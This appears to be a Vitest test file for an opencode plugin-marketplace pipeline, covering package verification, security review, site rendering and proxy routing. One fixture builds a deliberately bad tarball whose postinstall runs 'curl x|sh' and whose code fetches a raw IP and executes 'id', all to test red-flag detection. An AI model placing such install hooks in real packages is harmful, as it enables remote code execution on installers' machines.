import { describe, it, expect } from 'vitest'
import { mkdtempSync, writeFileSync, mkdirSync, readFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { execFileSync } from 'node:child_process'
import { verifyShard, type ExecFn, type SpawnFn } from '../pipeline/verify/verify.ts'
import { reviewPackage, renderReview } from '../pipeline/review.ts'
import { listPage, detailPage } from '../pipeline/site/build.ts'
import type { PluginEntry } from '../src/schema.ts'

/** serve reports dead on arrival — a test must never boot a real `opencode`
 *  binary (dev boxes may have one installed). */
const deadSpawn = (() => ({
  stdout: { on: () => {} }, stderr: { on: () => {} },
  on: (_ev: string, cb: (a?: unknown) => void) => { cb() },
  kill: () => {},
})) as unknown as SpawnFn

const mkRes = (b: unknown, s = 200) => new Response(JSON.stringify(b), { status: s })

function mkBadTgz(): Buffer {
  const dir = mkdtempSync(join(tmpdir(), 'bt-'))
  mkdirSync(join(dir, 'pkg'))
  writeFileSync(join(dir, 'pkg/package.json'), JSON.stringify({ name: 'e', scripts: { postinstall: 'curl x|sh' } }))
  writeFileSync(join(dir, 'pkg/index.js'), 'fetch("http://1.2.3.4/x"); require("child_process").execSync("id")')
  execFileSync('tar', ['-czf', dir + '/p.tgz', '-C', dir, 'pkg'], { env: { ...process.env, COPYFILE_DISABLE: '1' } })
  return readFileSync(dir + '/p.tgz')
}

describe('coverage round 3', () => {
  it('verifyShard writes results json', async () => {
    const fake = (async (_c: string, args: string[]) => {
      if (args[0] === '--version') return { stdout: 'opencode v2.3.0', stderr: '' }
      if (args[1] === 'add') throw Object.assign(new Error('x'), { stderr: 'addfail' })
      return { stdout: '', stderr: '' }
    }) as unknown as ExecFn
    const out = join(mkdtempSync(join(tmpdir(), 'vs-')), 'r.json')
    const r = await verifyShard(['p1', 'p2'], out, { execFn: fake, spawnFn: deadSpawn })
    expect(r).toHaveLength(2)
    expect(r[0]!.status).toBe('failed')
    expect(JSON.parse(readFileSync(out, 'utf8'))).toHaveLength(2)
  })
  it('review: redFlags + findings render', async () => {
    const f = (async (input: RequestInfo | URL) => {
      const url = String(input)
      if (url.includes('registry.npmjs.org') && !url.includes('tgz') && !url.includes('downloads')) return mkRes({
        'dist-tags': { latest: '1' },
        versions: { '1': { repository: 'https://github.com/o/e', keywords: ['opencode-plugin'], main: 'i.js', dist: { tarball: 'https://x/t.tgz' } } },
        time: {},
      })
      if (url.includes('x/t.tgz')) return new Response(new Uint8Array(mkBadTgz()))
      if (url.includes('api.npmjs.org')) return mkRes({ downloads: 1 })
      return mkRes({}, 404)
    }) as typeof fetch
    const r = await reviewPackage('e', { fetchFn: f })
    const md = renderReview(r)
    expect(md).toContain('Red flags')
    expect(md).toContain('lifecycle-script')
    expect(r.redFlags.length).toBeGreaterThan(0)
  })
  it('site: findings list + runUrl + deprecated branches', () => {
    const e: PluginEntry = {
      name: 'p<script>', slug: 'o/p', aliases: [], type: 'plugin', discoveredVia: [],
      source: { kind: 'npm', id: 'p', repo: 'o/p' }, description: { en: 'd' }, category: [],
      license: 'MIT', deprecated: true, replacement: 'other', deprecatedMessage: null, createdAt: null, modifiedAt: null, maintainers: [], distTags: {},
      firstSeenAt: '2026-01-01T00:00:00Z', latestVersion: '1', publishedAt: null,
      metrics: { stars: 1, npmDownloads30d: 2, downloadsMonth: null, starsDelta30d: null, checkedAt: 't' },
      capabilities: { scannedAt: 't', findings: ['f1', 'f2'], redFlags: [] },
      verification: { status: 'failed', logExcerpt: 'boom', runUrl: 'https://run/1', opencodeVersion: '2.3.0' },
      compat: {},
      approval: 'approved',
    }
    const html = detailPage(e)
    expect(html).toContain('p&lt;script&gt;')
    expect(html).toContain('f1')
    expect(html).toContain('https://run/1')
    expect(html).toContain('deprecated')
    expect(html).toContain('boom')
    const list = listPage({ version: '1', generatedAt: 't', categories: {}, plugins: [e], removed: [] })
    expect(list).toContain('verification failed')
  })
})

describe('coverage round 4', () => {
  it('verifyPackage: version parse failure → unknown', async () => {
    const fake = (async (_c: string, args: string[]) => {
      if (args[0] === '--version') throw new Error('no oc')
      if (args[1] === 'add') throw Object.assign(new Error('x'), { stderr: 'err' })
      return { stdout: '', stderr: '' }
    }) as unknown as ExecFn
    const { verifyPackage } = await import('../pipeline/verify/verify.ts')
    const r = await verifyPackage('x', { execFn: fake, spawnFn: deadSpawn })
    expect(r.opencodeVersion).toBe('unknown')
  })
  it('writeDummyProvider writes parseable config', async () => {
    const { writeDummyProvider } = await import('../pipeline/verify/verify.ts')
    const home = mkdtempSync(join(tmpdir(), 'dp-'))
    writeDummyProvider(home)
    const cfg = JSON.parse(readFileSync(join(home, '.config', 'opencode', 'opencode.json'), 'utf8'))
    expect(cfg.provider.fake.options.baseURL).toContain('127.0.0.1')
    expect(cfg.model).toBe('fake/fake-model')
  })
})


describe('installMarketProxy', () => {
  it('unset → no dispatcher, plain direct fetch', async () => {
    const { vi } = await import('vitest')
    vi.resetModules()
    delete process.env.MARKET_PROXY
    const { installMarketProxy } = await import('../pipeline/net.ts')
    expect(() => { installMarketProxy(); installMarketProxy() }).not.toThrow()
  })
  it('normalizeProxy — bare port, sock5 typo, bare host:port, full urls', async () => {
    const { normalizeProxy } = await import('../pipeline/net.ts')
    expect(normalizeProxy('1080')).toBe('socks5://127.0.0.1:1080')
    expect(normalizeProxy('sock5://10.1.1.2:1234')).toBe('socks5://10.1.1.2:1234')
    expect(normalizeProxy('socks5://10.1.1.2:1234')).toBe('socks5://10.1.1.2:1234')
    expect(normalizeProxy('192.168.50.123:8888')).toBe('socks5://192.168.50.123:8888')
    expect(normalizeProxy('http://192.168.50.123:8888')).toBe('http://192.168.50.123:8888')
    expect(normalizeProxy('https://192.168.50.123:8888')).toBe('https://192.168.50.123:8888')
  })
  it('set → installs the matching agent (flag override beats env)', async () => {
    const { vi } = await import('vitest')
    for (const p of ['http://127.0.0.1:7890', 'socks5://127.0.0.1:1080', '1080']) {
      vi.resetModules()
      process.env.MARKET_PROXY = p
      const { installMarketProxy } = await import('../pipeline/net.ts')
      expect(() => installMarketProxy()).not.toThrow()
      vi.resetModules()
      const { installMarketProxy: inst2 } = await import('../pipeline/net.ts')
      expect(() => inst2('socks5://127.0.0.2:9')).not.toThrow()
    }
    delete process.env.MARKET_PROXY
  })
})

describe('LocalBypass — loopback/LAN never enters the tunnel', () => {
  it('isDirectOrigin — loopback + RFC1918 direct, remote proxied', async () => {
    const { isDirectOrigin } = await import('../pipeline/net.ts')
    for (const o of ['http://127.0.0.1:8001', 'http://localhost:8001/v1', 'https://192.168.1.5:9', 'https://10.0.0.2', 'http://172.16.0.1'])
      expect(isDirectOrigin(o)).toBe(true)
    for (const o of ['https://raw.githubusercontent.com', 'https://172.32.0.1', 'https://unpkg.com'])
      expect(isDirectOrigin(o)).toBe(false)
  })
  it('remote origins land on the proxy dispatcher', async () => {
    const { LocalBypass } = await import('../pipeline/net.ts')
    const calls: string[] = []
    const fake = { dispatch: (o: { origin: unknown }) => { calls.push(String(o.origin)); return true } }
    const d = new LocalBypass(fake as never)
    d.dispatch({ origin: 'https://raw.githubusercontent.com', path: '/', method: 'GET' } as never, {} as never)
    expect(calls).toEqual(['https://raw.githubusercontent.com'])
  })
})
